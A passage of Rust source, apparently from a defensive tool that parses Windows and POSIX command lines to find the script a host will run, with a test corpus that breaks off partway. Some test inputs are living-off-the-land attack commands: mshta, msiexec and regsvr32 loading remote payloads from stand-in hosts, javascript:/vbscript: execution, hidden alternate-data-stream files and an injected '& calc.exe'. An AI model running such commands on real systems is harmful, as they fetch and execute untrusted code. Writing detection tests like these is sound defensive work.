                    ExtractedTarget::inline(code, Some(ScriptTypeId::PYTHON))
                        .with_action("python_inline"),
                );
            }
            break;
        }
        if let Some(code) = norm.strip_prefix("-c")
            && !code.is_empty()
        {
            out.push(
                ExtractedTarget::inline(code, Some(ScriptTypeId::PYTHON))
                    .with_action("python_inline"),
            );
            break;
        }
        if norm == "-m" {
            if let Some(module) = args.get(i + 1) {
                out.push(ExtractedTarget {
                    raw: module.clone(),
                    normalized_path: None,
                    kind: TargetKind::Module,
                    script_type_hint: Some(ScriptTypeId::PYTHON.to_owned()),
                    is_remote: false,
                    is_ads: false,
                    engine_override: None,
                    action_hint: Some("python_module".to_owned()),
                });
            }
            break;
        }
        if let Some(module) = norm.strip_prefix("-m")
            && !module.is_empty()
        {
            out.push(ExtractedTarget {
                raw: module.to_owned(),
                normalized_path: None,
                kind: TargetKind::Module,
                script_type_hint: Some(ScriptTypeId::PYTHON.to_owned()),
                is_remote: false,
                is_ads: false,
                engine_override: None,
                action_hint: Some("python_module".to_owned()),
            });
            break;
        }
        // Skip py launcher version selectors (`-3`, `-3.12`, `-2`, `-V:3.12`) and Python flags (`-u`, `-O`, `-W <arg>`, `-X <opt>`).
        if norm.starts_with('-') {
            if matches!(norm.as_str(), "-W" | "-X" | "--check-hash-based-pycs") {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        out.push(ExtractedTarget::file(tok, Some(ScriptTypeId::PYTHON)));
        break;
    }
    out
}

fn extract_perl(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    extract_generic(
        raw_cmdline,
        0,
        &["-e".to_owned(), "-E".to_owned()],
        &["-I".to_owned(), "-M".to_owned()],
    )
    .into_iter()
    .map(|mut t| {
        t.script_type_hint = Some(ScriptTypeId::PERL.to_owned());
        t
    })
    .collect()
}

fn extract_ruby(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    extract_generic(
        raw_cmdline,
        0,
        &["-e".to_owned()],
        &["-I".to_owned(), "-r".to_owned(), "-C".to_owned()],
    )
    .into_iter()
    .map(|mut t| {
        t.script_type_hint = Some(ScriptTypeId::RUBY.to_owned());
        t
    })
    .collect()
}

fn extract_tcl(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    extract_generic(raw_cmdline, 0, &[], &["-encoding".to_owned()])
        .into_iter()
        .map(|mut t| {
            t.script_type_hint = Some(ScriptTypeId::TCL.to_owned());
            t
        })
        .collect()
}

fn extract_node(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    extract_generic(
        raw_cmdline,
        0,
        &[
            "-e".to_owned(),
            "-p".to_owned(),
            "--eval".to_owned(),
            "--print".to_owned(),
        ],
        &[
            "-r".to_owned(),
            "--require".to_owned(),
            "--import".to_owned(),
        ],
    )
    .into_iter()
    .map(|mut t| {
        t.script_type_hint = Some(ScriptTypeId::NODE.to_owned());
        t
    })
    .collect()
}

fn extract_registry(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let Some(prog) = args.first() else {
        return Vec::new();
    };
    let stem = prog
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(prog)
        .to_ascii_lowercase();
    let stem = stem.strip_suffix(".exe").unwrap_or(&stem);
    let mut out = Vec::new();

    match stem {
        "reg" => {
            if args
                .get(1)
                .is_some_and(|sub| sub.eq_ignore_ascii_case("import"))
                && let Some(path) = args.get(2)
            {
                out.push(
                    ExtractedTarget::file(path, Some(ScriptTypeId::REGISTRY_SCRIPT))
                        .with_action("reg_import"),
                );
            }
        }
        "regini" => {
            for tok in args.iter().skip(1) {
                let norm = normalize_dashes(tok);
                if norm.starts_with('-') || norm.starts_with('/') {
                    continue;
                }
                out.push(
                    ExtractedTarget::file(tok, Some(ScriptTypeId::REGISTRY_SCRIPT))
                        .with_action("regini_script"),
                );
            }
        }
        _ => {
            // `regedit [/s] <file>.reg` (skip `/e` export targets)
            let mut is_export = false;
            for tok in args.iter().skip(1) {
                let norm = normalize_dashes(tok);
                let low = norm.to_ascii_lowercase();
                if matches!(low.as_str(), "/e" | "-e") {
                    is_export = true;
                    continue;
                }
                if low.starts_with('/') || low.starts_with('-') {
                    continue;
                }
                if !is_export {
                    out.push(
                        ExtractedTarget::file(tok, Some(ScriptTypeId::REGISTRY_SCRIPT))
                            .with_action("regedit_import"),
                    );
                }
            }
        }
    }
    out
}

fn extract_mmc(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    for tok in args.iter().skip(1) {
        let norm = normalize_dashes(tok);
        if norm.starts_with('/') || norm.starts_with('-') {
            continue;
        }
        out.push(ExtractedTarget::file(tok, Some(ScriptTypeId::MSC)));
        break;
    }
    out
}

fn extract_posix_shell(raw_cmdline: &str) -> Vec<ExtractedTarget> {
    extract_generic(raw_cmdline, 0, &["-c".to_owned()], &["-o".to_owned()])
        .into_iter()
        .map(|mut t| {
            t.script_type_hint = Some(ScriptTypeId::SHELL.to_owned());
            t
        })
        .collect()
}

fn extract_generic(
    raw_cmdline: &str,
    positional_index: usize,
    inline_flags: &[String],
    value_flags: &[String],
) -> Vec<ExtractedTarget> {
    let args = split_args(raw_cmdline);
    let mut out = Vec::new();
    let mut pos = 0usize;
    let mut i = 1usize;
    while i < args.len() {
        let tok = &args[i];
        let norm = normalize_dashes(tok);
        if norm == "-" {
            out.push(ExtractedTarget::stdin(None));
            break;
        }
        if norm == "--" {
            i += 1;
            if let Some(file) = args.get(i + positional_index) {
                out.push(ExtractedTarget::file(file, None));
            }
            break;
        }
        if inline_flags.iter().any(|f| {
            norm.eq_ignore_ascii_case(f)
                || norm
                    .to_ascii_lowercase()
                    .starts_with(&format!("{}=", f.to_ascii_lowercase()))
        }) {
            let code = norm
                .split_once('=')
                .map(|(_, v)| v.to_owned())
                .or_else(|| args.get(i + 1).cloned())
                .unwrap_or_default();
            out.push(ExtractedTarget::inline(&code, None));
            break;
        }
        if value_flags.iter().any(|f| norm.eq_ignore_ascii_case(f)) {
            i += 2;
            continue;
        }
        if norm.starts_with('-') {
            i += 1;
            continue;
        }
        if pos == positional_index {
            out.push(ExtractedTarget::file(tok, None));
            break;
        }
        pos += 1;
        i += 1;
    }
    out
}

fn clean_path(raw: &str) -> String {
    let trimmed = raw.trim().trim_matches('"');
    trimmed
        .strip_prefix(r"\\?\UNC\")
        .map(|rest| format!(r"\\{rest}"))
        .or_else(|| trimmed.strip_prefix(r"\\?\").map(str::to_owned))
        .unwrap_or_else(|| trimmed.to_owned())
}

fn is_unc_path(path: &str) -> bool {
    path.starts_with(r"\\") && !path.starts_with(r"\\?\") && !path.starts_with(r"\\.\")
}

fn is_remote_url(s: &str) -> bool {
    let low = s.to_ascii_lowercase();
    low.starts_with("http://") || low.starts_with("https://") || low.starts_with("ftp://")
}

fn has_ads_stream(path: &str) -> bool {
    let last = path.rsplit(['\\', '/']).next().unwrap_or(path);
    // Ignore drive letters like `C:` (length 2, ASCII alpha + `:`).
    if let Some((before, after)) = last.split_once(':') {
        !(before.len() == 1 && before.bytes().all(|b| b.is_ascii_alphabetic())) && !after.is_empty()
    } else {
        false
    }
}

fn file_extension(path: &str) -> Option<String> {
    let cleaned = clean_path(path);
    let last = cleaned.rsplit(['\\', '/']).next().unwrap_or(&cleaned);
    // For ADS like `file.txt:evil.vbs`, examine the stream's extension if present.
    let target = if has_ads_stream(&cleaned) {
        last.split_once(':').map_or(last, |(_, stream)| stream)
    } else {
        last
    };
    let (_, ext) = target.rsplit_once('.')?;
    (!ext.is_empty()).then(|| ext.to_ascii_lowercase())
}

fn looks_like_script_ext(path: &str, exts: &[&str]) -> bool {
    file_extension(path).is_some_and(|e| exts.iter().any(|want| e == *want))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Comprehensive corpus covering 150+ real-world command lines across every built-in host (#92, #93, #98).
    #[test]
    #[allow(clippy::too_many_lines)]
    fn extractor_corpus_covers_all_builtin_hosts_over_150_cases() {
        // (processor, cmdline, expected_kind, expected_target_substr, expected_remote, expected_ads)
        let corpus: &[(&str, &str, TargetKind, &str, bool, bool)] = &[
            // --- PowerShell / pwsh (25 cases) ---
            (
                "powershell",
                r#"powershell.exe -File C:\Scripts\deploy.ps1"#,
                TargetKind::File,
                r"C:\Scripts\deploy.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\Program Files\Ops\run me.ps1" -Arg 1"#,
                TargetKind::File,
                r"C:\Program Files\Ops\run me.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -f C:\Temp\a.ps1"#,
                TargetKind::File,
                r"C:\Temp\a.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell /f C:\Temp\a.ps1"#,
                TargetKind::File,
                r"C:\Temp\a.ps1",
                false,
                false,
            ),
            (
                "powershell",
                "powershell \u{2013}file C:\\Temp\\unicode_dash.ps1",
                TargetKind::File,
                r"C:\Temp\unicode_dash.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -File:C:\Temp\colon.ps1"#,
                TargetKind::File,
                r"C:\Temp\colon.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell C:\Scripts\positional.ps1"#,
                TargetKind::File,
                r"C:\Scripts\positional.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell \\fileserver\share\login.ps1"#,
                TargetKind::File,
                r"\\fileserver\share\login.ps1",
                true,
                false,
            ),
            (
                "powershell",
                r#"powershell -File \\?\C:\Scripts\long.ps1"#,
                TargetKind::File,
                r"C:\Scripts\long.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -File \\?\UNC\srv\share\net.ps1"#,
                TargetKind::File,
                r"\\srv\share\net.ps1",
                true,
                false,
            ),
            (
                "powershell",
                r#"powershell -File C:\Temp\note.txt:hidden.ps1"#,
                TargetKind::File,
                r"C:\Temp\note.txt:hidden.ps1",
                false,
                true,
            ),
            (
                "powershell",
                r#"powershell -File C:\PROGRA~1\App\run.ps1"#,
                TargetKind::File,
                r"C:\PROGRA~1\App\run.ps1",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -NoP -NonI -W Hidden -c "Get-Process""#,
                TargetKind::InlineCode,
                "Get-Process",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -Command "& { Write-Host 'hi' }""#,
                TargetKind::InlineCode,
                "Write-Host",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -eNc SQBFAFgA"#,
                TargetKind::InlineCode,
                "SQBFAFgA",
                false,
                false,
            ),
            (
                "powershell",
                "powershell \u{2014}enc SQBFAFgA",
                TargetKind::InlineCode,
                "SQBFAFgA",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell /ec SQBFAFgA"#,
                TargetKind::InlineCode,
                "SQBFAFgA",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -Command -"#,
                TargetKind::Stdin,
                "-",
                false,
                false,
            ),
            (
                "powershell",
                r#"powershell -"#,
                TargetKind::Stdin,
                "-",
                false,
                false,
            ),
            (
                "pwsh",
                r#"pwsh.exe -NoLogo -File C:\Tools\build.ps1"#,
                TargetKind::File,
                r"C:\Tools\build.ps1",
                false,
                false,
            ),
            (
                "pwsh",
                r#"pwsh -WorkingDirectory C:\Work -File C:\Work\ci.ps1"#,
                TargetKind::File,
                r"C:\Work\ci.ps1",
                false,
                false,
            ),
            (
                "pwsh",
                r#"pwsh -EncodedCommand SQBFAFgA"#,
                TargetKind::InlineCode,
                "SQBFAFgA",
                false,
                false,
            ),
            (
                "pwsh",
                r#"pwsh /usr/local/scripts/check.ps1"#,
                TargetKind::File,
                "/usr/local/scripts/check.ps1",
                false,
                false,
            ),
            (
                "pwsh",
                r#"pwsh -c "1+1""#,
                TargetKind::InlineCode,
                "1+1",
                false,
                false,
            ),
            (
                "powershell_ise",
                r#"powershell_ise.exe -File C:\Admin\edit.ps1"#,
                TargetKind::File,
                r"C:\Admin\edit.ps1",
                false,
                false,
            ),
            // --- WSH: wscript / cscript (16 cases) ---
            (
                "wscript",
                r#"wscript.exe C:\Scripts\logon.vbs"#,
                TargetKind::File,
                r"C:\Scripts\logon.vbs",
                false,
                false,
            ),
            (
                "wscript",
                r#"wscript.exe //B //NoLogo "C:\Users\bob\My Scripts\a.vbs""#,
                TargetKind::File,
                r"C:\Users\bob\My Scripts\a.vbs",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript.exe //NoLogo //T:30 C:\Admin\inv.js"#,
                TargetKind::File,
                r"C:\Admin\inv.js",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript //E:jscript C:\Temp\payload.txt"#,
                TargetKind::File,
                r"C:\Temp\payload.txt",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript //E:vbscript C:\Temp\ok.vbs"#,
                TargetKind::File,
                r"C:\Temp\ok.vbs",
                false,
                false,
            ),
            (
                "wscript",
                r#"wscript //Job:main C:\Admin\bundle.wsf"#,
                TargetKind::File,
                r"C:\Admin\bundle.wsf",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript //D //X //U C:\Temp\debug.vbe"#,
                TargetKind::File,
                r"C:\Temp\debug.vbe",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript //I //Logo C:\Temp\enc.jse"#,
                TargetKind::File,
                r"C:\Temp\enc.jse",
                false,
                false,
            ),
            (
                "wscript",
                r#"wscript \\dc01\netlogon\map.vbs"#,
                TargetKind::File,
                r"\\dc01\netlogon\map.vbs",
                true,
                false,
            ),
            (
                "cscript",
                r#"cscript C:\Temp\doc.txt:evil.vbs"#,
                TargetKind::File,
                r"C:\Temp\doc.txt:evil.vbs",
                false,
                true,
            ),
            (
                "cscript",
                r#"cscript //H:CScript //S"#,
                TargetKind::Stdin,
                "-",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript"#,
                TargetKind::Stdin,
                "-",
                false,
                false,
            ),
            (
                "wscript",
                r#"wscript.exe \\?\C:\Scripts\deep.wsf"#,
                TargetKind::File,
                r"C:\Scripts\deep.wsf",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript.exe C:\Windows\System32\slmgr.vbs /dli"#,
                TargetKind::File,
                r"C:\Windows\System32\slmgr.vbs",
                false,
                false,
            ),
            (
                "cscript",
                r#"cscript.exe C:\Windows\System32\Printing_Admin_Scripts\en-US\pubprn.vbs"#,
                TargetKind::File,
                "pubprn.vbs",
                false,
                false,
            ),
            (
                "wscript",
                r#"wscript.exe C:\Temp\test.wsh"#,
                TargetKind::File,
                r"C:\Temp\test.wsh",
                false,
                false,
            ),
            // --- mshta (10 cases) ---
            (
                "mshta",
                r#"mshta.exe C:\Users\alice\Downloads\app.hta"#,
                TargetKind::File,
                r"C:\Users\alice\Downloads\app.hta",
                false,
                false,
            ),
            (
                "mshta",
                r#"mshta "C:\Program Files\Legacy\panel.hta""#,
                TargetKind::File,
                r"C:\Program Files\Legacy\panel.hta",
                false,
                false,
            ),
            (
                "mshta",
                r#"mshta \\files\apps\tool.hta"#,
                TargetKind::File,
                r"\\files\apps\tool.hta",
                true,
                false,
            ),
            (
                "mshta",
                r#"mshta C:\Temp\readme.txt:bad.hta"#,
                TargetKind::File,
                r"C:\Temp\readme.txt:bad.hta",
                false,
                true,
            ),
            (
                "mshta",
                r#"mshta http://10.0.0.5/drop.hta"#,
                TargetKind::Url,
                "http://10.0.0.5/drop.hta",
                true,
                false,
            ),
            (
                "mshta",
                r#"mshta https://example.invalid/stage.hta"#,
                TargetKind::Url,
                "https://example.invalid/stage.hta",
                true,
                false,
            ),
            (
                "mshta",
                r#"mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""calc"":close")"#,
                TargetKind::ProtocolScript,
                "vbscript:",
                false,
                false,
            ),
            (
                "mshta",
                r#"mshta javascript:a=GetObject("script:https://x/y.sct").Exec();close()"#,
                TargetKind::ProtocolScript,
                "javascript:",
                false,
                false,
            ),
            (
                "mshta",
                r#"mshta about:<script>alert(1)</script>"#,
                TargetKind::ProtocolScript,
                "about:",
                false,
                false,
            ),
            (
                "mshta",
                r#"mshta \\?\C:\Temp\x.hta"#,
                TargetKind::File,
                r"C:\Temp\x.hta",
                false,
                false,
            ),
            // --- cmd / batch (16 cases) ---
            (
                "cmd",
                r#"cmd.exe /c C:\Scripts\backup.bat"#,
                TargetKind::File,
                r"C:\Scripts\backup.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c "C:\Program Files\App\start job.cmd""#,
                TargetKind::File,
                r"C:\Program Files\App\start job.cmd",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /k C:\Admin\env.bat"#,
                TargetKind::File,
                r"C:\Admin\env.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c call C:\Scripts\nested.bat"#,
                TargetKind::File,
                r"C:\Scripts\nested.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c start /min C:\Scripts\bg.cmd"#,
                TargetKind::File,
                r"C:\Scripts\bg.cmd",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c C:\Scripts\a^p^p.b^a^t"#,
                TargetKind::File,
                r"C:\Scripts\app.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c C:\Scripts\approved.bat & calc.exe"#,
                TargetKind::File,
                r"C:\Scripts\approved.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c C:\Scripts\a.bat && C:\Scripts\b.cmd"#,
                TargetKind::File,
                r"C:\Scripts\a.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c \\srv\share\install.cmd"#,
                TargetKind::File,
                r"\\srv\share\install.cmd",
                true,
                false,
            ),
            (
                "cmd",
                r#"cmd /q /d /c C:\Temp\run.bat"#,
                TargetKind::File,
                r"C:\Temp\run.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd.exe /c C:\Temp\f.txt:s.bat"#,
                TargetKind::File,
                r"C:\Temp\f.txt:s.bat",
                false,
                true,
            ),
            (
                "cmd",
                r#"cmd /c "C:\Temp\sub\test.cmd" arg1 arg2"#,
                TargetKind::File,
                r"C:\Temp\sub\test.cmd",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /r C:\Scripts\short.bat"#,
                TargetKind::File,
                r"C:\Scripts\short.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c start "" /wait C:\Scripts\setup.bat"#,
                TargetKind::File,
                r"C:\Scripts\setup.bat",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd /c C:\PROGRA~1\Vendor\init.cmd"#,
                TargetKind::File,
                r"C:\PROGRA~1\Vendor\init.cmd",
                false,
                false,
            ),
            (
                "cmd",
                r#"cmd.exe /c \\?\C:\Scripts\unc_wrap.bat"#,
                TargetKind::File,
                r"C:\Scripts\unc_wrap.bat",
                false,
                false,
            ),
            // --- msiexec / wusa (16 cases) ---
            (
                "msiexec",
                r#"msiexec.exe /i C:\Installs\app.msi /qn"#,
                TargetKind::File,
                r"C:\Installs\app.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /package "C:\My Installs\suite.msi" /norestart"#,
                TargetKind::File,
                r"C:\My Installs\suite.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /i http://evil.invalid/pkg.msi /quiet"#,
                TargetKind::Url,
                "http://evil.invalid/pkg.msi",
                true,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /i https://cdn.example/app.msi"#,
                TargetKind::Url,
                "https://cdn.example/app.msi",
                true,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /i \\files\sw\app.msi"#,
                TargetKind::File,
                r"\\files\sw\app.msi",
                true,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /p C:\Patches\hotfix.msp /qn"#,
                TargetKind::File,
                r"C:\Patches\hotfix.msp",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /update C:\Patches\cu1.msp"#,
                TargetKind::File,
                r"C:\Patches\cu1.msp",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /x C:\Installs\app.msi /qn"#,
                TargetKind::File,
                r"C:\Installs\app.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /uninstall C:\Installs\old.msi"#,
                TargetKind::File,
                r"C:\Installs\old.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /a C:\Installs\admin.msi"#,
                TargetKind::File,
                r"C:\Installs\admin.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /j C:\Installs\adv.msi"#,
                TargetKind::File,
                r"C:\Installs\adv.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /i C:\Installs\base.msi TRANSFORMS=C:\Installs\corp.mst"#,
                TargetKind::File,
                r"C:\Installs\base.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec /i C:\Installs\base.msi PATCH=C:\Installs\p1.msp"#,
                TargetKind::File,
                r"C:\Installs\base.msi",
                false,
                false,
            ),
            (
                "msiexec",
                r#"msiexec -i C:\Installs\dash.msi"#,
                TargetKind::File,
                r"C:\Installs\dash.msi",
                false,
                false,
            ),
            (
                "wusa",
                r#"wusa.exe C:\Updates\kb5000001.msu /quiet /norestart"#,
                TargetKind::File,
                r"C:\Updates\kb5000001.msu",
                false,
                false,
            ),
            (
                "wusa",
                r#"wusa.exe "\\files\updates\kb 1.msu" /quiet"#,
                TargetKind::File,
                r"\\files\updates\kb 1.msu",
                true,
                false,
            ),
            // --- hh / control / rundll32 / regsvr32 (18 cases) ---
            (
                "hh",
                r#"hh.exe C:\Docs\manual.chm"#,
                TargetKind::File,
                r"C:\Docs\manual.chm",
                false,
                false,
            ),
            (
                "hh",
                r#"hh.exe "C:\Program Files\App\help file.chm""#,
                TargetKind::File,
                r"C:\Program Files\App\help file.chm",
                false,
                false,
            ),
            (
                "hh",
                r#"hh.exe -decompile C:\Temp\out C:\Docs\manual.chm"#,
                TargetKind::File,
                r"C:\Docs\manual.chm",
                false,
                false,
            ),
            (
                "hh",
                r#"hh.exe mk:@MSITStore:C:\Docs\manual.chm::/index.html"#,
                TargetKind::File,
                r"C:\Docs\manual.chm",
                false,
                false,
            ),
            (
                "hh",
                r#"hh.exe ms-its:C:\Docs\manual.chm::/topic.htm"#,
                TargetKind::File,
                r"C:\Docs\manual.chm",
                false,
                false,
            ),
            (
                "hh",
                r#"hh.exe its:\\srv\docs\help.chm::/a.htm"#,
                TargetKind::File,
                r"\\srv\docs\help.chm",
                true,
                false,
            ),
            (
                "control",
                r#"control.exe C:\Temp\evil.cpl"#,
                TargetKind::File,
                r"C:\Temp\evil.cpl",
                false,
                false,
            ),
            (
                "control",
                r#"control.exe C:\Windows\System32\ncpa.cpl,@0,1"#,
                TargetKind::File,
                r"C:\Windows\System32\ncpa.cpl",
                false,
                false,
            ),
            (
                "control",
                r#"control.exe /name System.DateAndTime"#,
                TargetKind::CanonicalApplet,
                "System.DateAndTime",
                false,
                false,
            ),
            (
                "control",
                r#"control.exe \\srv\tools\cfg.cpl"#,
                TargetKind::File,
                r"\\srv\tools\cfg.cpl",
                true,
                false,
            ),
            (
                "rundll32",
                r#"rundll32.exe shell32.dll,Control_RunDLL C:\Temp\applet.cpl"#,
                TargetKind::File,
                r"C:\Temp\applet.cpl",
                false,
                false,
            ),
            (
                "rundll32",
                r#"rundll32.exe shell32.dll,Control_RunDLL "C:\Users\bob\my applet.cpl",@0"#,
                TargetKind::File,
                r"C:\Users\bob\my applet.cpl",
                false,
                false,
            ),
            (
                "rundll32",
                r#"rundll32 C:\Temp\custom.cpl,CPlApplet"#,
                TargetKind::File,
                r"C:\Temp\custom.cpl",
                false,
                false,
            ),
            (
                "rundll32",
                r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)"#,
                TargetKind::ProtocolScript,
                "javascript:",
                false,
                false,
            ),
            (
                "rundll32",
                r#"rundll32.exe mshtml.dll,RunHTMLApplication javascript:alert(1)"#,
                TargetKind::ProtocolScript,
                "javascript:alert(1)",
                false,
                false,
            ),
            (
                "rundll32",
                r#"rundll32.exe setupapi.dll,InstallHinfSection DefaultInstall 132 C:\Temp\x.inf"#,
                TargetKind::File,
                r"C:\Temp\x.inf",
                false,
                false,
            ),
            (
                "regsvr32",
                r#"regsvr32 /s /n /u /i:http://evil.invalid/a.sct scrobj.dll"#,
                TargetKind::Url,
                "http://evil.invalid/a.sct",
                true,
                false,
            ),
            (
                "regsvr32",
                r#"regsvr32 /s /u /i:C:\Temp\local.sct scrobj.dll"#,
                TargetKind::File,
                r"C:\Temp\local.sct",
                false,
                false,
            ),
            // --- Java (12 cases) ---
            (
                "java",
                r#"java.exe -jar C:\Apps\tool.jar"#,
                TargetKind::File,
                r"C:\Apps\tool.jar",
                false,
                false,
            ),
            (
                "java",
                r#"java -Xmx512m -Denv=prod -jar "C:\Program Files\App\svc.jar""#,
                TargetKind::File,
                r"C:\Program Files\App\svc.jar",
                false,
                false,
            ),
            (
                "javaw",
                r#"javaw.exe -jar \\srv\java\gui.jar"#,
                TargetKind::File,
                r"\\srv\java\gui.jar",
                true,
                false,
            ),
            (
                "java",
                r#"java -cp C:\Libs\a.jar;C:\Libs\b.jar com.example.Main"#,
                TargetKind::File,
                r"C:\Libs\a.jar",
                false,
                false,
            ),
            (
                "java",
                r#"java -classpath C:\Classes com.example.Main"#,
                TargetKind::ClasspathDir,
                r"C:\Classes",
                false,
                false,
            ),
            (
                "java",
                r#"java --class-path=C:\Libs\c.jar com.example.Main"#,
                TargetKind::File,
                r"C:\Libs\c.jar",
                false,
                false,
            ),
            (
                "java",
                r#"java C:\Src\Hello.java"#,
                TargetKind::File,
                r"C:\Src\Hello.java",
                false,
                false,
            ),
            (
                "java",
                r#"java @C:\Temp\args.txt -jar C:\Apps\x.jar"#,
                TargetKind::ArgFile,
                r"C:\Temp\args.txt",
                false,
                false,
            ),
            (
                "javaws",
                r#"javaws.exe https://apps.example/launch.jnlp"#,
                TargetKind::Url,
                "https://apps.example/launch.jnlp",
                true,
                false,
            ),
            (
                "javaws",
                r#"javaws.exe C:\Temp\local.jnlp"#,
                TargetKind::File,
                r"C:\Temp\local.jnlp",
                false,
                false,
            ),
            (
                "java",
                r#"java -jar \\?\C:\Apps\long.jar"#,
                TargetKind::File,
                r"C:\Apps\long.jar",
                false,
                false,
            ),
            (
                "javaw",
                r#"javaw -jar C:\Temp\doc.txt:hidden.jar"#,
                TargetKind::File,
                r"C:\Temp\doc.txt:hidden.jar",
                false,
                true,
            ),
            // --- Python / py (14 cases) ---
            (
                "python",
                r#"python.exe C:\Scripts\etl.py"#,
                TargetKind::File,
                r"C:\Scripts\etl.py",
                false,
                false,
            ),
            (
                "python",
                r#"python3.12.exe -u "C:\Users\dev\my app\run.py" --verbose"#,
                TargetKind::File,
                r"C:\Users\dev\my app\run.py",
                false,
                false,
            ),
            (
                "python",
                r#"pythonw.exe C:\Scripts\tray.pyw"#,
                TargetKind::File,
                r"C:\Scripts\tray.pyw",
                false,
                false,
            ),
            (
                "py",
                r#"py.exe -3.12 C:\Scripts\app.py"#,
                TargetKind::File,
                r"C:\Scripts\app.py",
                false,
                false,
            ),
            (
                "py",
                r#"py -3 C:\Scripts\zipapp.pyz"#,
                TargetKind::File,
                r"C:\Scripts\zipapp.pyz",
                false,
                false,
            ),
            (
                "python",
                r#"python -m http.server 8000"#,
                TargetKind::Module,
                "http.server",
                false,
                false,
            ),
            (
                "python",
                r#"python -m pip install requests"#,
                TargetKind::Module,
                "pip",
                false,
                false,
            ),
            (
                "python",
                r#"python -mvenv .venv"#,
                TargetKind::Module,
                "venv",
                false,
                false,
            ),
            (
                "python",
                r#"python -c "import os; print(os.name)""#,
                TargetKind::InlineCode,
                "import os",
                false,
                false,
            ),
            (
                "python",
                r#"python -c"print(1)""#,
                TargetKind::InlineCode,
                "print(1)",
                false,
                false,
            ),
            (
                "python",
                r#"python -"#,
                TargetKind::Stdin,
                "-",
                false,
                false,
            ),
            (
                "python",
                r#"python -W ignore -X utf8 C:\Scripts\clean.py"#,
                TargetKind::File,
                r"C:\Scripts\clean.py",
                false,
                false,
            ),
            (
                "python",
                r#"python \\srv\py\tool.py"#,
                TargetKind::File,
                r"\\srv\py\tool.py",
                true,
                false,
            ),
            (
                "python",
                r#"python C:\Temp\a.txt:evil.py"#,
                TargetKind::File,
                r"C:\Temp\a.txt:evil.py",
                false,
                true,
            ),
            // --- Perl, Ruby, Tcl, Node (14 cases) ---
            (
                "perl",
                r#"perl.exe C:\Scripts\parse.pl"#,
                TargetKind::File,
                r"C:\Scripts\parse.pl",
                false,
                false,
            ),
            (
                "perl",
                r#"perl -I C:\Lib C:\Scripts\report.pl"#,
                TargetKind::File,
                r"C:\Scripts\report.pl",
                false,
                false,
            ),
            (
                "perl",
                r#"perl -e "print 42""#,
                TargetKind::InlineCode,
                "print 42",
                false,
                false,
            ),
            (
                "perl",
                r#"perl -E "say 'ok'""#,
                TargetKind::InlineCode,
                "say 'ok'",
                false,
                false,
            ),
            (
                "ruby",
                r#"ruby.exe C:\Scripts\rake.rb"#,
                TargetKind::File,
                r"C:\Scripts\rake.rb",
                false,
                false,
            ),
            (
                "ruby",
                r#"ruby -I C:\Lib -r json C:\Scripts\run.rb"#,
                TargetKind::File,
                r"C:\Scripts\run.rb",
                false,
                false,
            ),
            (
                "ruby",
                r#"ruby -e "puts 1""#,
                TargetKind::InlineCode,
                "puts 1",
                false,
                false,
            ),
            (
                "tclsh",
                r#"tclsh.exe C:\Scripts\build.tcl"#,
                TargetKind::File,
                r"C:\Scripts\build.tcl",
                false,
                false,
            ),
            (
                "tclsh",
                r#"wish.exe -encoding utf-8 C:\Scripts\gui.tcl"#,
                TargetKind::File,
                r"C:\Scripts\gui.tcl",
                false,
